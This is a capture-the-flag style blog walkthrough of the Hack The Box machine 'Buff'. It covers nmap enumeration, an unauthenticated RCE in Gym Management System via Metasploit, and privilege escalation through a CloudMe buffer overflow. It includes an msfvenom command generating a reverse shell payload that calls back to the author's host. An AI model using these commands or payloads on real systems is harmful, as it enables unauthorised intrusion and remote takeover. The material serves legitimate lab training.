---
title: "Hackthebox Buff Walkthrough"
description: "Hackthebox Buff Walkthrough"
date: 2026-11-27 10:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Buff,Walkthrough,Windows]
image :
    path : /assets/img/buff/banner.png
---

- Buff is a Windows Easy Level Machine . we find a Gym Management System web app that is vulnerable to an unauthenticated remote code execution , which lands us a shell as shaun . from there we spot a CloudMe instance listening only on localhost , forward it out and pop a buffer overflow against it to land as the Administrator .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- starting with the nmap scan .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Buff]
└─$ nmap -sC -sV -p- 10.129.25.107 --min-rate=5000 -oN buff.nmap   
PORT     STATE SERVICE    VERSION
7680/tcp open  pando-pub?
8080/tcp open  http       Apache httpd 2.4.43 ((Win64) OpenSSL/1.1.1g PHP/7.4.6)
|_http-title: mrb3n's Bro Hut
```

- there is a web application on 8080 called mrb3n's Bro Hut . poking around the site i found it is running the Gym Management System software , and the version on the page is a well known one with a public exploit .

![](/assets/img/buff/20251220095131.png)

![](/assets/img/buff/20251220095809.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the Gym Management System has an unauthenticated file upload / RCE . i used a metasploit module for it , pointed it at the box and got a php meterpreter session back as shaun .

```
msf exploit(multi/http/gym_mgmt_system_unauth_rce) > set rhosts 10.129.25.107
msf exploit(multi/http/gym_mgmt_system_unauth_rce) > set rport 8080
msf exploit(multi/http/gym_mgmt_system_unauth_rce) > exploit
[*] Meterpreter session 1 opened
meterpreter > sysinfo
Computer     : BUFF
OS           : Windows NT BUFF 10.0 build 17134 (Windows 10) AMD64
Meterpreter  : php/windows
```

- the user flag is in shaun's desktop , and in the Downloads folder i noticed a copy of CloudMe_1112.exe which is a big hint for the privesc .

```
shaun@BUFF:C:\Users\shaun# tree /F
ÃÄÄÄDesktop
³       nc64.exe
³       user.txt
³       winPEASx64.exe
ÃÄÄÄDownloads
³       CloudMe_1112.exe
```

```
C:\Users\shaun\Desktop> type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- checking the listening ports showed that CloudMe is running and bound to 127.0.0.1:8888 , which means it is only reachable from the box itself . CloudMe 1.11.2 has a public buffer overflow exploit , so the plan is to forward that local port out to my machine and fire the overflow .

```
shaun@BUFF:C:\Users\shaun\Downloads# netstat -ano
  TCP    127.0.0.1:3306         0.0.0.0:0              LISTENING       5040
...
```

- i grabbed the CloudMe 1.11.2 exploit from exploit-db and swapped its shellcode for an msfvenom reverse shell payload with the bad characters filtered out .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Buff]
└─$ msfvenom -a x86 -p windows/shell_reverse_tcp LHOST=10.10.14.69 LPORT=3322 -b '\x00\x0A\x0D' -f python -v payload
```

- after setting up a port forward so that my local 8888 reached the box's CloudMe service , i ran the exploit and my listener caught a shell running as the Administrator .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Buff]
└─$ python3 48389.py
```

```
C:\Windows\system32>whoami
buff\administrator
C:\Windows\system32>type C:\Users\Administrator\Desktop\root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
